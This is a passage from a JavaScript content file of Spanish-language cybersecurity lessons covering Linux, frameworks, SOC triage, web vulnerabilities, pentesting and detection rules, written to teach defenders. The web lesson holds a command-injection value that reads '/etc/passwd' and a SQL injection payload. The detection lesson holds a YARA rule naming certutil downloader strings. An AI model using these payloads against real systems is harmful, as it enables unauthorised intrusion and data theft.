// Traducción al español de las lecciones de Operaciones de
// Ciberseguridad (37/37, completo: cy-linux …
// secplus-thirdparty-scenarios en orden de lecciones;
// secplus-netarch-scenarios … secplus-thirdparty-scenarios
// añadidas el 2026-12-22) — solo fuente
// de autoría, leída por
// scripts/export-content.mjs. Nunca importar desde el código de la
// aplicación: los cuerpos premium traducidos pasan por la API de
// contenido con derecho de acceso, igual que el inglés.
// Estructura estrictamente paralela a ../cyber.js — la prueba de
// paridad src/i18n/lessonI18n.test.js lo verifica. Los comandos y el
// código quedan en inglés; los comentarios y rótulos se traducen.

const code = (...lines) => lines.join('\n');

/** @type {Record<string, import('../../schema').LessonContent>} */
export default {
  'cy-linux': {
    overview: [
      'La mayoría de los servidores, las herramientas de seguridad y la infraestructura de los atacantes funcionan con Linux. Los analistas leen sus registros (logs), los evaluadores viven en su shell, y ambos necesitan detectar de un vistazo un permiso peligroso o un proceso sospechoso.',
      'Esta lección cubre la navegación y la búsqueda, los permisos y `chmod`, dónde viven las cuentas y los hash de contraseñas, los registros de autenticación, `sudo` y SUID, los procesos y los sockets, las tuberías (pipelines) y base64.',
    ],
    learn: [
      {
        heading: 'Moverse y encontrar cosas',
        body: [
          '`pwd` imprime el directorio actual, `cd` lo cambia y `ls` lo lista. `ls -la` incluye los archivos ocultos, cuyos nombres empiezan con un punto (como `.bashrc` o `.ssh`), que es justo donde suelen esconderse la persistencia y los secretos.',
          '`grep` busca un patrón en el texto: `grep -i "failed" /var/log/auth.log` encuentra los inicios de sesión fallidos, sin distinguir mayúsculas de minúsculas. La tubería `|` envía la salida de un comando a la entrada del siguiente, de modo que herramientas pequeñas se combinan en comandos de una línea muy potentes.',
        ],
      },
      {
        heading: 'Permisos, cuentas y privilegios',
        body: [
          'Los permisos son lectura (4), escritura (2) y ejecución (1), definidos para el propietario, el grupo y todos los demás. `chmod 600 key.pem` da al propietario lectura y escritura y a nadie más ningún acceso; SSH se niega a usar una clave privada que otros puedan leer.',
          '`/etc/passwd` lista las cuentas, pero ya no contiene los hash de contraseñas. Los hash viven en `/etc/shadow`, legible solo por root.',
          '`sudo` ejecuta un comando como otro usuario, root por defecto. Las reglas de sudo demasiado amplias (por ejemplo, permitir un editor o un intérprete como root) son una vía de escalación de privilegios, así que audita sudoers. Un binario SUID se ejecuta con los privilegios de su propietario y no con los de quien lo llama; los binarios SUID de root son un objetivo clásico de escalación, catalogados en GTFOBins.',
        ],
      },
      {
        heading: 'Registros, procesos y estado de la red',
        body: [
          'En Debian y Ubuntu, los eventos de autenticación de SSH y sudo van a `/var/log/auth.log`; los sistemas de la familia RHEL usan `/var/log/secure`, y los equipos con systemd exponen todo a través de `journalctl`.',
          '`ps aux` (o `top` y `htop`) muestra los procesos en ejecución. Busca procesos padre extraños, nombres que imitan procesos del sistema o un uso de CPU alto sin explicación. `ss -tulpn` lista los sockets TCP y UDP en escucha junto con el proceso propietario.',
          'Base64 es una codificación, no cifrado: `base64 -d` lo revierte al instante. Los atacantes lo usan para colar cargas útiles (payloads) a través de filtros ingenuos, así que decodifica todo lo sospechoso que encuentres en registros o scripts.',
        ],
      },
    ],
    examples: [
      {
        title: 'Principales orígenes de inicios de sesión SSH fallidos',
        code: code(
          'grep "Failed password" /var/log/auth.log \\',
          '  | grep -oE "from [0-9.]+" | cut -d" " -f2 \\',
          '  | sort | uniq -c | sort -nr | head',
        ),
        explanation: 'Extrae la IP de origen de cada fallo, cuenta los duplicados y lista primero los orígenes más ruidosos.',
      },
      {
        title: 'Comprobaciones rápidas de escalación de privilegios',
        code: code(
          'sudo -l                                   # ¿qué puede ejecutar este usuario como root?',
          'find / -perm -4000 -type f 2>/dev/null    # binarios SUID',
          'ls -la ~/.ssh                             # claves y authorized_keys',
          'ss -tulpn                                 # puertos en escucha inesperados',
        ),
        explanation: 'Los defensores ejecutan esto para encontrar debilidades antes que los atacantes; compara la lista SUID con GTFOBins.',
      },
    ],
    cheatSheet: [
      ['pwd / cd / ls -la', 'Dónde estoy / moverme / listar, incluidos los ocultos'],
      ['grep -i', 'Buscar texto, sin distinguir mayúsculas'],
      ['|', 'Enviar la salida al siguiente comando'],
      ['chmod 600', 'Solo lectura/escritura del propietario (r4 w2 x1)'],
      ['/etc/shadow', 'Hash de contraseñas (solo root)'],
      ['/var/log/auth.log', 'Autenticación SSH/sudo (RHEL: /var/log/secure)'],
      ['sudo', 'Ejecutar como otro usuario; auditar sudoers'],
      ['SUID', 'Se ejecuta como el propietario del archivo; ver GTFOBins'],
      ['ps aux / ss -tulpn', 'Procesos / sockets en escucha'],
      ['base64 -d', 'Decodificar: codificación, no cifrado'],
    ],
    further_reading: [
      { title: 'Manual de Linux: chmod(1)', url: 'https://man7.org/linux/man-pages/man1/chmod.1.html' },
      { title: 'Manual de Linux: journalctl(1)', url: 'https://man7.org/linux/man-pages/man1/journalctl.1.html' },
      { title: 'Introduction to Linux — The Linux Documentation Project', url: 'https://tldp.org/LDP/intro-linux/html/' },
    ],
  },

  'cy-frameworks': {
    overview: [
      'Los marcos de referencia (frameworks) dan a los defensores un mapa compartido de cómo se desarrollan los ataques y de qué debe cubrir un programa de seguridad. Permiten a un SOC decir «no tenemos cobertura para el movimiento lateral» en lugar de «nos sentimos expuestos».',
      'Esta lección cubre las tácticas y técnicas de MITRE ATT&CK, la Cyber Kill Chain, NIST CSF 2.0, el Modelo Diamante (Diamond Model), la Pirámide del Dolor (Pyramid of Pain), STIX/TAXII, el equipo púrpura (purple teaming) y OSINT.',
    ],
    learn: [
      {
        heading: 'MITRE ATT&CK',
        body: [
          'ATT&CK es una base de conocimiento del comportamiento real de los adversarios. Las tácticas son el porqué, el objetivo del atacante en cada etapa; las técnicas son el cómo. El acceso inicial (Initial Access) es conseguir un primer punto de apoyo (phishing, explotar una aplicación expuesta a Internet, cuentas válidas). La persistencia (Persistence) es quedarse después de un reinicio (tareas programadas, claves run, cuentas nuevas). El movimiento lateral (Lateral Movement) es pasar a otros equipos (RDP, recursos compartidos administrativos SMB, pass-the-hash).',
          'Cada técnica tiene un ID como T1053 (Scheduled Task/Job), lo que permite que herramientas, detecciones e informes se refieran exactamente al mismo comportamiento.',
        ],
      },
      {
        heading: 'Kill Chain, CSF y el Modelo Diamante',
        body: [
          'La Cyber Kill Chain de Lockheed Martin tiene siete fases. Romper cualquier eslabón detiene el ataque.',
          { stack: {
            title: 'La Cyber Kill Chain',
            items: [
              { badge: '1', name: 'Reconocimiento', does: 'Investigar el objetivo: personas, sistemas, servicios expuestos.' },
              { badge: '2', name: 'Armamentización', does: 'Combinar un exploit con una carga útil, como un documento malicioso.' },
              { badge: '3', name: 'Entrega', does: 'Enviar el arma: correo de phishing, enlace malicioso, USB abandonado.' },
              { badge: '4', name: 'Explotación', does: 'Activar la vulnerabilidad para ejecutar código en el objetivo.' },
              { badge: '5', name: 'Instalación', does: 'Instalar malware o una puerta trasera para la persistencia.' },
              { badge: '6', name: 'Comando y control', does: 'Abrir un canal para que el atacante dirija el equipo comprometido.' },
              { badge: '7', name: 'Acciones sobre los objetivos', does: 'Hacer lo que vinieron a hacer: robar, cifrar o destruir datos.' },
            ],
          } },
          'NIST CSF 2.0 (2024) organiza todo un programa de seguridad en seis funciones.',
          { stack: {
            title: 'Funciones de NIST CSF 2.0',
            items: [
              { badge: 'GV', name: 'Gobernar (Govern)', tag: 'Nuevo en 2.0', does: 'Contexto organizacional, estrategia de riesgos, políticas y supervisión de la cadena de suministro; se sitúa sobre las otras cinco.' },
              { badge: 'ID', name: 'Identificar (Identify)', does: 'Comprender los activos, los riesgos y el contexto del negocio.' },
              { badge: 'PR', name: 'Proteger (Protect)', does: 'Salvaguardas que limitan o contienen un incidente.' },
              { badge: 'DE', name: 'Detectar (Detect)', does: 'Encontrar rápidamente los eventos de ciberseguridad.' },
              { badge: 'RS', name: 'Responder (Respond)', does: 'Actuar ante un incidente detectado.' },
              { badge: 'RC', name: 'Recuperar (Recover)', does: 'Restaurar capacidades y servicios.' },
            ],
          } },
          'El Modelo Diamante vincula cuatro características de cada intrusión (adversario, capacidad, infraestructura y víctima), lo que ayuda a los analistas a pivotar desde un elemento conocido para descubrir los demás.',
        ],
      },
      {
        heading: 'Pirámide del Dolor y compartir inteligencia',
        body: [
          'La Pirámide del Dolor clasifica los tipos de indicadores según cuánto les duele a los atacantes cuando los bloqueas. Apunta las detecciones lo más alto que puedas.',
          { stack: {
            title: 'La Pirámide del Dolor, de arriba abajo',
            items: [
              { badge: '6', name: 'TTP', tag: 'Difícil', does: 'Tácticas, técnicas y procedimientos. Cambiar el comportamiento es caro, así que esto es lo que más duele.' },
              { badge: '5', name: 'Herramientas', tag: 'Desafiante', does: 'Obliga al atacante a encontrar o crear herramientas nuevas.' },
              { badge: '4', name: 'Artefactos de equipo y de red', tag: 'Molesto', does: 'Claves de registro, rutas de archivos, agentes de usuario, patrones de URI.' },
              { badge: '3', name: 'Nombres de dominio', tag: 'Simple', does: 'Baratos de registrar, pero requieren algo de esfuerzo para reemplazarlos.' },
              { badge: '2', name: 'Direcciones IP', tag: 'Fácil', does: 'Trivial rotarlas a través de proxies y equipos en la nube.' },
              { badge: '1', name: 'Valores hash', tag: 'Trivial', does: 'Cambia un byte y el hash cambia.' },
            ],
          } },
          'STIX es un formato estándar para describir inteligencia de amenazas, y TAXII es el transporte para intercambiarla, de modo que las herramientas pueden compartir IoC automáticamente.',
        ],
      },
      {
        heading: 'Equipos púrpura y OSINT',
        body: [
          'Un equipo púrpura es el equipo rojo y el azul trabajando juntos: atacar, observar si la detección se activó, ajustar, repetir. Mejora la detección mucho más rápido que un informe entregado semanas después.',
          'OSINT es inteligencia de fuentes disponibles públicamente: motores de búsqueda, redes sociales, registros DNS y registros de transparencia de certificados. Los atacantes la usan para el reconocimiento, así que los defensores deberían saber qué revela sobre ellos.',
        ],
      },
    ],
    examples: [
      {
        title: 'Mapear un control entre marcos de referencia',
        code: 'Necesidad: autenticación multifactor para el acceso remoto\n\nNIST CSF 2.0     PR.AA  (Gestión de identidades, autenticación y control de acceso)\nISO/IEC 27001    Anexo A 5.17 Información de autenticación, 8.5 Autenticación segura\nCIS Controls v8  6.4 Exigir MFA para el acceso remoto a la red\nPCI DSS v4.0     8.4.3 MFA para el acceso remoto a la red',
        explanation: 'Un control bien documentado puede satisfacer varios marcos de referencia a la vez. Un mapeo como este evita que los equipos construyan el mismo control cuatro veces para cuatro auditorías.',
      },
    ],
    cheatSheet: [
      ['Táctica vs. técnica en ATT&CK', 'Objetivo (porqué) vs. método (cómo)'],
      ['Acceso inicial', 'Primer punto de apoyo: phishing, aplicaciones públicas, cuentas válidas'],
      ['Persistencia', 'Sobrevivir al reinicio: tareas, claves run, cuentas'],
      ['Movimiento lateral', 'Otros equipos: RDP, SMB, pass-the-hash'],
      ['Kill Chain', 'Reconocer → Armar → Entregar → Explotar → Instalar → C2 → Acciones'],
      ['NIST CSF 2.0', 'Gobernar, Identificar, Proteger, Detectar, Responder, Recuperar'],
      ['Modelo Diamante', 'Adversario, capacidad, infraestructura, víctima'],
      ['Pirámide del Dolor', 'Hash/IP fáciles para los atacantes; TTP lo más difícil'],
      ['STIX / TAXII', 'Formato de inteligencia / transporte'],
      ['Equipo púrpura', 'Rojo + azul ajustando juntos'],
      ['OSINT', 'Inteligencia de fuentes públicas'],
    ],
    further_reading: [
      { title: 'MITRE ATT&CK', url: 'https://attack.mitre.org/' },
      { title: 'Marco de Ciberseguridad del NIST (NIST Cybersecurity Framework)', url: 'https://www.nist.gov/cyberframework' },
      { title: 'Cyber Kill Chain — Lockheed Martin', url: 'https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html' },
    ],
  },

  'cy-soc': {
    overview: [
      'Un centro de operaciones de seguridad (SOC) convierte una avalancha de alertas en unas pocas decisiones seguras. Los analistas que conocen los eventos de registro clave, saben leer un encabezado de correo y entienden qué prueba y qué no prueba una búsqueda de hash son los que escalan lo correcto.',
      'Esta lección cubre los niveles del SOC, los eventos de seguridad de Windows que todo analista memoriza, Sysmon, la autenticación de correo, los entornos aislados (sandboxes) y las búsquedas de hash, la calidad de las alertas y la fatiga por alertas.',
    ],
    learn: [
      {
        heading: 'Cómo se organiza un SOC',
        body: [
          'El Nivel 1 clasifica las alertas: validarlas, enriquecerlas con contexto y escalar las reales. El Nivel 2 investiga en profundidad; el Nivel 3 caza amenazas y maneja incidentes mayores. Unos criterios de escalación claros mantienen al Nivel 1 rápido y consistente.',
          'Un verdadero positivo es una alerta que se activó ante actividad genuinamente maliciosa; un falso positivo se activó ante actividad benigna. Seguir ambas tasas mide la calidad de la detección. La fatiga por alertas, analistas abrumados por el ruido que pasan por alto ataques reales, es el mayor enemigo del SOC. Ajusta las detecciones, suprime la actividad conocida como buena y automatiza el enriquecimiento.',
        ],
      },
      {
        heading: 'Eventos de Windows que debes saber por número',
        body: [
          '4624 es un inicio de sesión exitoso y 4625 uno fallido; el tipo de inicio de sesión te dice cómo (el tipo 10 es RemoteInteractive, es decir, RDP). 4672 significa que se asignaron privilegios especiales a un nuevo inicio de sesión, lo que indica un administrador. 4720 significa que se creó una cuenta de usuario, y una inesperada es un indicador de persistencia. 1102 significa que se borró el registro de auditoría de seguridad, un fuerte indicador de antiforense.',
          'Sysmon es una herramienta gratuita de Microsoft que registra mucho más detalle que los valores predeterminados. Su ID de evento 1 registra la creación de procesos con la línea de comandos completa, lo que es invaluable para atrapar PowerShell malicioso y actividad de vivir de la tierra (living-off-the-land).',
        ],
      },
      {
        heading: 'Análisis de phishing',
        body: [
          'Cada servidor de correo que maneja un mensaje añade un encabezado `Received`, así que leerlos de abajo hacia arriba traza la ruta que el mensaje realmente tomó.',
          'SPF lista qué servidores pueden enviar por un dominio, DKIM firma el mensaje para que la manipulación sea detectable, y DMARC comprueba que esos resultados se alineen con la dirección From visible y dice a los receptores qué hacer ante un fallo (none, quarantine, reject).',
          'Un entorno aislado (sandbox) es un entorno separado donde ejecutas un archivo sospechoso y observas su comportamiento: archivos soltados, claves de registro cambiadas, llamadas de red realizadas. Una búsqueda de hash en un servicio como VirusTotal te dice si ese archivo exacto es conocido como malicioso, pero cambiar un solo byte cambia el hash, así que «sin resultados» prueba muy poco.',
        ],
      },
    ],
    examples: [
      {
        title: 'Nota de alerta de Nivel 1',
        code: 'Alerta:    Viaje imposible - j.smith (Lisboa 08:02, Singapur 08:40)\nRevisado:  IP de Singapur = nodo de salida de VPN comercial; sin aviso MFA registrado\n           La computadora portátil de j.smith muestra el Wi-Fi de la oficina de Lisboa a las 08:40\nVeredicto: Probable robo de token (reutilización de sesión sin MFA)\nAcción:    Sesiones revocadas, contraseña restablecida, escalado a Nivel 2 (P2)\nTicket:    INC-48213',
        explanation: 'Una buena nota registra qué se revisó, el veredicto y la acción, para que el siguiente analista pueda continuar sin rehacer el trabajo.',
      },
    ],
    cheatSheet: [
      ['Nivel 1 / 2 / 3', 'Clasificar / investigar / cazar e incidentes mayores'],
      ['4624 / 4625', 'Inicio de sesión exitoso / fallido (tipo 10 = RDP)'],
      ['4672', 'Privilegios especiales asignados'],
      ['4720', 'Cuenta de usuario creada'],
      ['1102', 'Registro de seguridad borrado'],
      ['Sysmon ID 1', 'Creación de procesos con línea de comandos'],
      ['Encabezados Received', 'Leer de abajo hacia arriba'],
      ['SPF / DKIM / DMARC', 'Remitentes permitidos / firma / alineación + política'],
      ['Sandbox', 'Ejecutar de forma segura, observar el comportamiento'],
      ['Búsqueda de hash', 'Archivo exacto conocido como malo; la ausencia prueba poco'],
      ['Fatiga por alertas', 'Ajustar, suprimir lo conocido como bueno, automatizar'],
    ],
    further_reading: [
      { title: 'NIST SP 800-61 Rev. 2: Computer Security Incident Handling Guide', url: 'https://csrc.nist.gov/pubs/sp/800/61/r2/final' },
      { title: 'ID de eventos de seguridad de Windows que debes monitorear — Microsoft Learn', url: 'https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/appendix-l--events-to-monitor' },
      { title: 'SANS Internet Storm Center', url: 'https://isc.sans.edu/' },
    ],
  },

  'cy-web': {
    overview: [
      'Las aplicaciones web son la puerta principal de la mayoría de las organizaciones y la vía de entrada más común para los atacantes. El OWASP Top 10 es la referencia compartida de lo que sale mal, y la mayor parte se reduce a confiar en las entradas o a saltarse una comprobación de autorización.',
      'Esta lección cubre el control de acceso roto e IDOR, SSRF, el recorrido de rutas (path traversal), XSS y los indicadores de cookies, las trampas de JWT, la inyección de comandos, la configuración incorrecta, la deserialización insegura, CSP y las herramientas usadas para probar todo eso.',
    ],
    learn: [
      {
        heading: 'Control de acceso e IDOR',
        body: [
          'El control de acceso roto (Broken Access Control) es el número uno en el OWASP Top 10 (2021). El ejemplo clásico es IDOR (Insecure Direct Object Reference, referencia directa insegura a objetos): cambiar `/account?id=123` a `124` muestra la cuenta de otra persona porque el servidor nunca comprobó la propiedad. Aplica la autorización en el servidor en cada solicitud, para cada objeto.',
        ],
      },
      {
        heading: 'Hacer que el servidor haga cosas: SSRF, recorrido de rutas, inyección de comandos',
        body: [
          'SSRF (server-side request forgery, falsificación de solicitudes del lado del servidor) hace que el servidor envíe solicitudes a destinos internos o no previstos. En la nube, el premio es el servicio de metadatos de la instancia en `169.254.169.254`, que puede entregar credenciales de IAM. IMDSv2 en AWS requiere un token de sesión obtenido con una solicitud PUT, lo que bloquea la mayoría de los SSRF.',
          'El recorrido de rutas usa secuencias `../` (a menudo codificadas en URL) para leer archivos fuera de la carpeta prevista. Canonicaliza las rutas y compáralas con una lista de permitidos. La inyección de comandos consigue que el servidor ejecute comandos del sistema operativo a través de una entrada, como un formulario de ping que acepta `8.8.8.8; cat /etc/passwd`.',
        ],
      },
      {
        heading: 'Atacar a otros usuarios: XSS y sesiones',
        body: [
          'El XSS almacenado guarda un script malicioso en el servidor para que se ejecute para cada visitante; el XSS reflejado rebota en una sola solicitud; el XSS de DOM vive por completo en el JavaScript del lado del cliente. Una política de seguridad de contenido (Content Security Policy, CSP) restringe desde dónde puede cargar scripts una página, una sólida capa de defensa en profundidad.',
          'Los indicadores de cookies importan: HttpOnly impide que JavaScript lea la cookie, Secure la envía solo por HTTPS, y SameSite limita su envío en solicitudes entre sitios. Con los JWT, prueba si el servidor acepta `alg: none` o usa una clave de firma débil y adivinable. Verifica siempre las firmas con un algoritmo fijo y esperado.',
        ],
      },
      {
        heading: 'Configuración incorrecta, deserialización y herramientas',
        body: [
          'La configuración de seguridad incorrecta (Security Misconfiguration) cubre valores predeterminados inseguros, mensajes de error detallados, almacenamiento abierto y funciones innecesarias; endurece con líneas base (baselines) y escaneo automatizado de configuración. La deserialización insegura, convertir datos serializados no confiables en objetos, puede llevar a la ejecución de código; la lista de 2021 la agrupa bajo fallos de integridad de software y datos (Software and Data Integrity Failures).',
          'Burp Suite (la edición Community es gratuita) es el proxy de interceptación estándar para pruebas web; OWASP ZAP es una alternativa totalmente gratuita. Practica solo en laboratorios y aplicaciones que estés autorizado a probar.',
        ],
      },
    ],
    examples: [
      {
        title: 'Inyección SQL y la solución',
        code: '# Vulnerable: la entrada se pega en el texto de la consulta\nq = "SELECT * FROM users WHERE name = \'" + name + "\'"\n# name = "\' OR \'1\'=\'1"  ->  devuelve todos los usuarios\n\n# Corregido: consulta parametrizada; la entrada es solo datos\ncur.execute("SELECT * FROM users WHERE name = %s", (name,))',
        explanation: 'El escape y las listas de bloqueo son frágiles. Las consultas parametrizadas separan el código de los datos, de modo que ninguna entrada puede cambiar la estructura de la consulta.',
      },
    ],
    cheatSheet: [
      ['OWASP n.º 1 (2021)', 'Control de acceso roto'],
      ['IDOR', 'Cambiar un ID, ver datos de otros'],
      ['SSRF', 'El servidor obtiene URL elegidas por el atacante; 169.254.169.254'],
      ['IMDSv2', 'Token de sesión (PUT) bloquea la mayoría de los SSRF'],
      ['Recorrido de rutas', '../ (codificado) escapa de la carpeta'],
      ['XSS almacenado / reflejado / DOM', 'Guardado / por solicitud / JS del lado del cliente'],
      ['HttpOnly / Secure / SameSite', 'Sin acceso JS / solo HTTPS / límites entre sitios'],
      ['Trampas de JWT', 'alg none, clave de firma débil'],
      ['Inyección de comandos', 'La entrada ejecuta comandos del SO'],
      ['CSP', 'Restringir orígenes de scripts; defensa en profundidad contra XSS'],
      ['Burp Suite / ZAP', 'Proxies de interceptación'],
    ],
    further_reading: [
      { title: 'OWASP Top 10', url: 'https://owasp.org/www-project-top-ten/' },
      { title: 'Serie de hojas de resumen de OWASP (Cheat Sheet Series)', url: 'https://cheatsheetseries.owasp.org/' },
      { title: 'PortSwigger Web Security Academy', url: 'https://portswigger.net/web-security' },
    ],
  },

  'cy-pentest': {
    overview: [
      'Una prueba de penetración (penetration test) es una simulación autorizada y con alcance definido de un ataque real, que termina con un informe que ayuda a la organización a corregir lo que se encontró. El método importa tanto como los exploits: sin autorización es un delito, y sin un informe claro es dinero desperdiciado.',
      'Esta lección cubre las reglas de compromiso y los tipos de prueba, el reconocimiento y el escaneo con nmap, la explotación con Metasploit, la escalación de privilegios, los ataques a credenciales de Windows, el crackeo, el pivoting y la elaboración de informes.',
    ],
    learn: [
      {
        heading: 'Antes del primer paquete',
        body: [
          'La autorización escrita y un alcance acordado, las reglas de compromiso (rules of engagement), deben existir antes de cualquier prueba: qué está dentro del alcance, qué está fuera de límites, las ventanas de prueba y los contactos de emergencia. Sin ellas, probar puede ser un delito.',
          'En una prueba de caja negra el evaluador no tiene conocimiento previo del objetivo; caja blanca significa conocimiento completo (arquitectura, código fuente); caja gris significa conocimiento parcial, como una cuenta de usuario normal.',
        ],
      },
      {
        heading: 'Reconocimiento y escaneo',
        body: [
          'El reconocimiento pasivo recopila información sin tocar el objetivo: WHOIS, OSINT, transparencia de certificados. El reconocimiento activo interactúa directamente, como hace el escaneo de puertos.',
          '`nmap -sS` ejecuta un escaneo TCP SYN («medio abierto»): envía SYN, lee SYN-ACK (abierto) o RST (cerrado) y nunca completa el apretón de manos (handshake). `-sV` añade detección de servicios y versiones, `-O` detecta el sistema operativo, y `-A` activa juntos la detección del SO, la detección de versiones, los scripts y traceroute.',
        ],
      },
      {
        heading: 'Explotación y escalación',
        body: [
          'Metasploit es un marco de explotación de módulos y cargas útiles que se maneja desde `msfconsole`; Meterpreter es su carga útil avanzada en memoria. La escalación de privilegios obtiene permisos más altos de los que tenías al empezar: vertical es de usuario a administrador, horizontal es de un usuario a otro.',
          'Pass-the-hash se autentica con un hash NTLM en lugar de la contraseña; mitígalo con LAPS, Credential Guard y un modelo de administración por niveles. Kerberoasting solicita tickets de servicio para cuentas con SPN y los crackea sin conexión; las contraseñas largas y aleatorias de cuentas de servicio o las cuentas de servicio administradas por grupo (gMSA) lo derrotan. Hashcat (o John the Ripper) crackea hash sin conexión con aceleración por GPU, y los hash fuertes y lentos se le resisten.',
          'El pivoting usa un equipo comprometido para llegar a redes que no eran directamente accesibles, a través de túneles SSH, proxies SOCKS o herramientas como chisel.',
        ],
      },
      {
        heading: 'Informe',
        body: [
          'El informe empieza con un resumen ejecutivo en términos de negocio (qué podría lograr un atacante y con qué urgencia actuar), seguido de los hallazgos con severidad, evidencia y pasos específicos de remediación. El informe es el producto por el que el cliente realmente paga.',
        ],
      },
    ],
    examples: [
      {
        title: 'Un primer escaneo típico de un objetivo autorizado',
        code: code(
          'nmap -sS -p- --min-rate 1000 -oA full 10.10.10.5   # todos los puertos TCP, medio abierto',
          'nmap -sV -sC -p 22,80,445 -oA services 10.10.10.5  # versiones + scripts predeterminados',
        ),
        explanation: 'Encuentra primero todos los puertos abiertos y luego toma la huella solo de esos. `-oA` guarda los resultados en todos los formatos para el informe.',
      },
    ],
    cheatSheet: [
      ['Reglas de compromiso', 'Autorización escrita + alcance primero'],
      ['Caja negra / gris / blanca', 'Ningún / parcial / completo conocimiento'],
      ['Reconocimiento pasivo vs. activo', 'OSINT, WHOIS vs. escaneo'],
      ['nmap -sS', 'Escaneo SYN medio abierto'],
      ['-sV / -O / -A', 'Versiones / SO / todo'],
      ['Metasploit', 'Marco de explotación; carga útil Meterpreter'],
      ['Escalación vertical vs. horizontal', 'Usuario → administrador vs. usuario → usuario'],
      ['Pass-the-hash', 'Hash NTLM como credencial; LAPS, Credential Guard'],
      ['Kerberoasting', 'Crackear tickets de servicio SPN; gMSA'],
      ['Hashcat / John', 'Crackeo sin conexión por GPU'],
      ['Pivoting', 'Tunelizar a través de un equipo comprometido'],
      ['Primera página del informe', 'Resumen ejecutivo en términos de negocio'],
    ],
    further_reading: [
      { title: 'NIST SP 800-115: Technical Guide to Information Security Testing and Assessment', url: 'https://csrc.nist.gov/pubs/sp/800/115/final' },
      { title: 'Guía de pruebas de seguridad web de OWASP (Web Security Testing Guide)', url: 'https://owasp.org/www-project-web-security-testing-guide/' },
      { title: 'Documentación de Kali Linux', url: 'https://www.kali.org/docs/' },
    ],
  },

  'cy-detection': {
    overview: [
      'La ingeniería de detección es escribir, probar y mantener las reglas que convierten registros en alertas. Bien hecha, es ingeniería de software aplicada al SOC: con control de versiones, probada y medida frente a técnicas reales de atacantes.',
      'Esta lección cubre las reglas Sigma, YARA y Snort/Suricata, la detección por firmas frente a la detección por anomalías, la cobertura de ATT&CK, la detección como código, los comportamientos de alto valor que conviene detectar y la validación de que las detecciones se activan.',
    ],
    learn: [
      {
        heading: 'Lenguajes de reglas',
        body: [
          'Sigma es un formato genérico, independiente del SIEM, para detecciones en registros: escribe la lógica una vez en YAML y luego conviértela a consultas de Splunk, Elastic o Microsoft Sentinel. Las reglas YARA identifican archivos de malware con cadenas y condiciones, y las usan escáneres y entornos aislados. Snort y Suricata son motores IDS/IPS de red de código abierto que comparan reglas de firmas con el tráfico.',
          'La detección por firmas coincide con patrones conocidos como malos: precisa, pero ciega ante ataques nuevos. La detección por anomalías marca desviaciones respecto a una línea base: atrapa lo nuevo, pero es más ruidosa.',
        ],
      },
      {
        heading: 'Cobertura y disciplina',
        body: [
          'Mapear cada detección a técnicas de ATT&CK muestra dónde tienes cobertura y dónde estás ciego; un mapa de calor de técnicas hace obvios los vacíos. La detección como código guarda las reglas en git, las prueba, las revisa como código y las despliega a través de CI.',
          'Valida que una detección funciona emulando la técnica de forma segura, por ejemplo con Atomic Red Team, y confirmando que la alerta se activa. Hazlo primero en un laboratorio o entorno controlado.',
        ],
      },
      {
        heading: 'Comportamientos que vale la pena detectar',
        body: [
          'El abuso de PowerShell suele mostrar comandos codificados (`-enc`) y descargadores (download cradles); activa el registro de bloques de script (Script Block Logging, ID de evento 4104) para ver el script decodificado. Vivir de la tierra significa abusar de herramientas integradas como `certutil` o `rundll32` (LOLBins). Son difíciles de bloquear, así que detecta pares de procesos padre/hijo y argumentos inusuales.',
          'El beaconing es malware que llama a su C2 a intervalos regulares, detectable por tiempos y tamaños de solicitud consistentes. La tunelización DNS esconde datos o C2 dentro de consultas DNS; busca subdominios largos y de alta entropía y volúmenes de consultas inusualmente altos hacia un dominio.',
        ],
      },
    ],
    examples: [
      {
        title: 'Una regla Sigma para PowerShell codificado',
        code: code(
          'title: Línea de comandos de PowerShell codificada',
          'logsource:',
          '  category: process_creation',
          '  product: windows',
          'detection:',
          '  selection:',
          '    Image|endswith: \\powershell.exe',
          '    CommandLine|contains:',
          '      - " -enc "',
          '      - " -EncodedCommand "',
          '  condition: selection',
          'level: medium',
          'tags:',
          '  - attack.execution',
          '  - attack.t1059.001',
        ),
        explanation: 'Escrita una vez, convertida con la CLI de Sigma al lenguaje de consulta del SIEM que uses, y etiquetada en ATT&CK para el mapeo de cobertura.',
      },
      {
        title: 'Una regla YARA mínima',
        code: code(
          'rule Suspicious_Downloader {',
          '  strings:',
          '    $a = "certutil -urlcache -split -f" nocase',
          '    $b = "FromBase64String" nocase',
          '  condition:',
          '    any of them',
          '}',
        ),
        explanation: 'Cadenas más una condición; las reglas reales añaden cadenas más específicas y comprobaciones de tipo de archivo para evitar falsos positivos.',
      },
    ],
    cheatSheet: [
      ['Sigma', 'Reglas de registro independientes del SIEM (YAML)'],
      ['YARA', 'Reglas de patrones para archivos de malware'],
      ['Snort / Suricata', 'Firmas IDS/IPS de red'],
      ['Firma vs. anomalía', 'Conocido como malo (precisa) vs. desviación (más ruidosa)'],
      ['Mapeo a ATT&CK', 'Medir cobertura, encontrar vacíos'],
      ['Detección como código', 'Git, pruebas, revisión, CI'],
      ['Evento 4104', 'Registro de bloques de script de PowerShell'],
      ['LOLBins', 'certutil, rundll32: vigilar padres y argumentos'],
      ['Beaconing', 'Llamadas regulares a C2: tiempo y tamaño'],
      ['Tunelización DNS', 'Subdominios largos y de alta entropía'],
      ['Atomic Red Team', 'Emular una técnica para probar una detección'],
    ],
    further_reading: [
      { title: 'Sigma — Formato genérico de firmas para sistemas SIEM', url: 'https://github.com/SigmaHQ/sigma' },
      { title: 'Reglas de detección de Elastic (Elastic Detection Rules)', url: 'https://github.com/elastic/detection-rules' },
      { title: 'MITRE ATT&CK — Técnicas empresariales', url: 'https://attack.mitre.org/techniques/enterprise/' },
    ],
  },

  'cy-ir-forensics': {
    overview: [
      'Cuando la prevención falla, la calidad de la respuesta decide el tamaño del daño. Una buena respuesta a incidentes detiene la propagación, preserva la evidencia necesaria para entender qué pasó y se comunica sin alertar al atacante.',
      'Esta lección cubre la evidencia volátil y las imágenes de memoria, las imágenes forenses y los bloqueadores de escritura, las retenciones legales (legal holds), las líneas de tiempo y los artefactos clave de Windows, la contención frente a la erradicación, la comunicación fuera de banda, los manuales de respuesta (playbooks), la notificación y las lecciones aprendidas.',
    ],
    learn: [
      {
        heading: 'Preservar la evidencia',
        body: [
